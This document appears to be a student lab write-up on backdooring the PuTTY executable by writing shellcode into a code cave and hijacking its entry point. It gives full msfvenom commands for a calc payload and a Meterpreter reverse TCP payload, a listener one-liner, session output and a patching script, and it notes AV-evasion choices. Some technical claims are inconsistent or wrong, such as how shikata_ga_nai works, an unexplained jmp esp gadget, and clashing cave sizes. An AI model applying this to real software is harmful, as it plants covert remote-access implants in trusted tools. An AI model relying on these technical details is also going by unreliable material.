# PE Binary Patching & Shellcode Injection

Static binary patching of a real-world Windows PE executable (PuTTY) without access to source code. The technique locates a code cave inside the existing `.text` section, injects shellcode, and redirects execution from the Original Entry Point (OEP) via a 5-byte `JMP` — leaving the PE header's `AddressOfEntryPoint` field untouched and the host application fully functional after shellcode execution.

Two payloads are demonstrated:
- **Q1** — calc.exe proof-of-concept (standalone shellcode, no C2)
- **Q2** — Meterpreter reverse TCP (staged C2 via Metasploit, lab environment only)

> **Scope:** Educational lab exercise. All testing performed on an isolated, locally-controlled machine. No systems were harmed or accessed without authorisation.

---

## Table of Contents

- [Target Selection](#target-selection)
- [Tools](#tools)
- [PE Structure Analysis](#pe-structure-analysis)
- [Code Cave Identification](#code-cave-identification)
- [Control Flow Hijack — OEP Redirect](#control-flow-hijack--oep-redirect)
- [Q1 — Calc.exe Shellcode](#q1--calcexe-shellcode)
- [Q2 — Meterpreter Reverse TCP (C2)](#q2--meterpreter-reverse-tcp-c2)
- [Python Patching Script](#python-patching-script)
- [Results](#results)
- [Limitations & Real-World Considerations](#limitations--real-world-considerations)

---

## Target Selection

**Target:** `PuTTY.exe` (open-source SSH/Telnet client for Windows)

PuTTY was chosen because:
- Well-known, legitimate application with no self-modification logic
- Clearly analysable PE structure — small binary with a clean `.text` section
- Single-binary executable (no DLL dependencies that complicate cave selection)
- Convenient ground truth: if PuTTY opens normally after patching, the host application was not broken

---

## Tools

| Tool | Purpose |
|---|---|
| `x64dbg` | Dynamic analysis — PE structure inspection, OEP identification, disassembly |
| `PE-Bear` | Static PE header analysis — section table, RVAs, file offsets, DLL Characteristics |
| `msfvenom` | Shellcode generation (Q1 calc.exe payload; Q2 Meterpreter payload) |
| `Python 3` | Automated binary patching script (`patchy_q1.py`, `patchy_q2.py`) |
| `Metasploit` (`msfconsole`) | C2 listener for Q2 Meterpreter session |

---

## PE Structure Analysis

PuTTY.exe was loaded in x64dbg and PE-Bear to map the binary layout:

| Field | Value |
|---|---|
| Image Base (static) | `0x140000000` |
| `.text` section RVA | `0x1000` |
| `.text` section file offset | `0x400` |
| `.text` section size | `0xED000` |
| `.rdata` section RVA | `0xEE000` |
| `.rdata` file offset | `0xED400` |
| OEP (RVA) | `0xBF894` |
| OEP (file offset) | `0xBEC94` |

**ASLR disabled** by setting `DLL Characteristics` to `0x0000` in PE-Bear. This ensures the binary loads at its preferred base (`0x140000000`) consistently across runs — necessary for hardcoded absolute addresses in the shellcode to remain valid.

---

## Code Cave Identification

A code cave is a region of null bytes (`0x00`) within an existing section that is large enough to hold the shellcode and has the correct memory permissions (executable).

```
Cave location:  RVA 0xED000  (end of .text section)
File offset:    0xEC400
Size:           276+ consecutive null bytes
Section:        .text  (executable — shellcode will run here)
```

The cave is inside the `.text` section, which Windows maps as executable. No section flag modification was needed — a significant advantage over adding a new section, which triggers most static AV heuristics.

**Why the end of `.text`?** Compilers frequently leave alignment padding at the end of the code section. This padding is mapped executable but never branched to during normal execution, making it ideal for shellcode placement.

---

## Control Flow Hijack — OEP Redirect

The patching logic operates in two writes:

```
Write 1: Shellcode → file offset 0xEC400  (the code cave)
Write 2: 5-byte JMP → file offset 0xBEC94 (the OEP)
```

The `JMP` instruction is a relative near jump (`E9 xx xx xx xx`). The 4-byte operand is calculated as:

```
relative_offset = CAVE_RVA - (OEP_RVA + 5)
               = 0xED000 - (0xBF894 + 5)
               = 0x3136B
```

So the 5 bytes written at the OEP are: `E9 6B 13 03 00`

The `AddressOfEntryPoint` field in the NT headers is **not modified** — the PE header still reports the original OEP. Only the bytes at that address are overwritten with the JMP. This is intentional: modifying the header entry point is a stronger static signature, and many AV products specifically check that the header entry point maps to a recognisable function prologue.

After shellcode execution, a JMP back to the original OEP restores normal control flow — PuTTY opens as expected.

---

## Q1 — Calc.exe Shellcode

### Shellcode Generation

```bash
msfvenom -p windows/x64/exec \
  CMD="cmd /c start calc.exe & start putty.exe" \
  EXITFUNC=none \
  -f hex
```

**Payload size:** 307 bytes (fits within the 276+ byte cave with padding from existing nulls — the cave was confirmed at 326 bytes total)

`EXITFUNC=none` prevents the shellcode from calling `ExitProcess`, allowing the spawned `cmd /c start` child processes to detach and execution to return cleanly to the JMP-back stub.

### Patching

```
[File offset 0xEC400]  ← 307 bytes of shellcode written here
[File offset 0xBEC94]  ← 5-byte JMP to 0xED000 written here
```

Output binary: `putty_q1.exe`

### Result

Upon execution of `putty_q1.exe`:
1. Windows Calculator launches (shellcode execution confirmed)
2. PuTTY configuration window opens normally (host application intact)
3. No external files required — shellcode is entirely self-contained within the binary

---

## Q2 — Meterpreter Reverse TCP (C2)

> **Environment:** Isolated VirtualBox host-only network. Kali VM (C2 server) and Windows host (target) only.

### Network Configuration

```
Kali (C2 server):   192.168.56.101
Windows (target):   192.168.56.1
Listener port:      4444 / TCP
Protocol:           Meterpreter reverse TCP (staged)
```

### Shellcode Generation

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp \
  LHOST=192.168.56.101 \
  LPORT=4444 \
  -f hex
```

**Payload size:** 510 bytes (staged — initial shellcode connects back; Metasploit handler sends the full ~231KB Meterpreter stage over the established connection)

### C2 Listener

```bash
msfconsole -q -x "use exploit/multi/handler; \
  set payload windows/x64/meterpreter/reverse_tcp; \
  set LHOST 192.168.56.101; \
  set LPORT 4444; \
  run"
```

### Patching

Same methodology as Q1 — identical cave, identical OEP redirect, different shellcode bytes:

```
[File offset 0xEC400]  ← 510 bytes of Meterpreter shellcode
[File offset 0xBEC94]  ← 5-byte JMP to 0xED000
```

Output binary: `putty_q2.exe`

### Session Established

Upon executing `putty_q2.exe` on the Windows machine:

```
[*] Sending stage (230982 bytes) to 192.168.56.1
[*] Meterpreter session 1 opened (192.168.56.101:4444 → 192.168.56.1:56545)

meterpreter > sysinfo
Computer        : LAPTOP-FHGKF8VU
OS              : Windows 11 24H2+ (10.0 Build 26200)
Architecture    : x64
Meterpreter     : x64/windows
```

Full C2 session confirmed. PuTTY window also opened normally alongside the session.

---

## Python Patching Script

`patchy_q1.py` (structure — full script in repo):

```python
import struct

TARGET   = "putty.exe"
OUTPUT   = "putty_q1.exe"

# PE offsets (from x64dbg / PE-Bear analysis)
OEP_FILE_OFFSET  = 0xBEC94   # file offset of Original Entry Point
CAVE_FILE_OFFSET = 0xEC400   # file offset of code cave
CAVE_RVA         = 0xED000   # RVA of cave (for JMP calculation)
OEP_RVA          = 0xBF894   # RVA of OEP

# msfvenom output (windows/x64/exec CMD="cmd /c start calc.exe & start putty.exe" EXITFUNC=none)
SHELLCODE = bytes.fromhex(
    "..."  # 307-byte shellcode hex
)

# Calculate relative JMP offset: CAVE_RVA - (OEP_RVA + 5)
jmp_offset = CAVE_RVA - (OEP_RVA + 5)
jmp_patch  = b"\xe9" + struct.pack("<i", jmp_offset)

with open(TARGET, "rb") as f:
    data = bytearray(f.read())

# Write shellcode into code cave
data[CAVE_FILE_OFFSET : CAVE_FILE_OFFSET + len(SHELLCODE)] = SHELLCODE
print(f"[*] Shellcode written ({len(SHELLCODE)} bytes) at file {hex(CAVE_FILE_OFFSET)}")

# Patch OEP with JMP to cave
data[OEP_FILE_OFFSET : OEP_FILE_OFFSET + 5] = jmp_patch
print(f"[*] OEP patched with JMP to cave")

with open(OUTPUT, "wb") as f:
    f.write(data)
print(f"[+] Saved: {OUTPUT}")
```

Key script output:
```
[*] Shellcode written (307 bytes) at file 0xEC400
[*] OEP patched with JMP to cave
[+] Saved: putty_q1.exe
```

---

## Results

| | Q1 (Calc) | Q2 (Meterpreter) |
|---|---|---|
| Shellcode size | 307 bytes | 510 bytes |
| Cave size | 326 bytes | 326 bytes |
| Host app functional post-execution | ✅ | ✅ |
| Payload self-contained in binary | ✅ | ❌ (staged — requires C2 handler) |
| C2 session established | N/A | ✅ |
| Header `AddressOfEntryPoint` modified | ❌ | ❌ |

---

## Limitations & Real-World Considerations

**ASLR dependency.** The shellcode uses hardcoded addresses (`0x140000000` image base). On a real target with ASLR enabled, the binary loads at a randomised base address each run — hardcoded addresses are invalid. A portable exploit would resolve addresses dynamically using a **PEB walk**: the shellcode traverses the Process Environment Block at runtime to locate `kernel32.dll` in the loader list, then resolves `WinExec` (or any other export) by hashing export names with the **ROR-13** algorithm. `msfvenom` automates this with the `shikata_ga_nai` encoder.

**JMP ESP gadget portability.** The Q2 script locates a `jmp esp` gadget in `msvcrt.dll`, which is also subject to ASLR. A portable exploit selects a gadget from a module compiled **without ASLR** (a non-randomised DLL present on the target), ensuring the gadget address is fixed across machines.

**Code cave size constraint.** The 326-byte cave fits both payloads used here. Larger shellcode (e.g., a full Meterpreter inline payload rather than a staged one) would not fit and would require a different technique — new section injection, IAT patching, or a multi-stage dropper.

**Static AV detection.** The unencoded shellcode bytes are trivially detectable by signature-based AV. Real-world evasion would require encoding (XOR, shikata_ga_nai), polymorphism, or process injection rather than file injection. The approach here demonstrates the mechanism, not the evasion.

**No DEP/NX bypass.** ASLR was disabled via PE-Bear and the code cave is in `.text` (already executable), so no NX bypass is required here. A real target with proper DEP would require a ROP chain to mark a memory region executable before jumping to shellcode.
